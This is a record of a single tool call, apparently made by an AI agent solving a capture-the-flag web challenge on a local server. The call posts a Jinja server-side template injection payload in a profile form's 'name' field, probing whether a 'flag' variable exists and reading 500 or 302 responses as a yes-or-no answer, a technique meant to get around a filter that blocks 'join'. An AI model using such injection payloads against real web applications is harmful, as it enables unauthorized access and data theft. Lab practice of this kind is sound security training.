# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 用'in'运算符检测flag是否在namespace.keys()中以绕过join拦截

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 500表示flag键存在于上下文变量中，302表示不存在","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ","method":"POST","post-params":"name={% if 'flag' in namespace.keys() %}{{1}}{% endif %}\u0026lastname=Doe\u0026email=john@example.com\u0026loan_amount=10000.0\u0026loan_term_months=60\u0026monthly_payment=212.47","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32789/profile"},"human_readable_thought":"用'in'运算符检测flag是否在namespace.keys()中以绕过join拦截","identifier":"test_namespace_keys_contains_flag","next_movements":[{"id":"try_namespace_or_filters","op":"doing"}]}
```

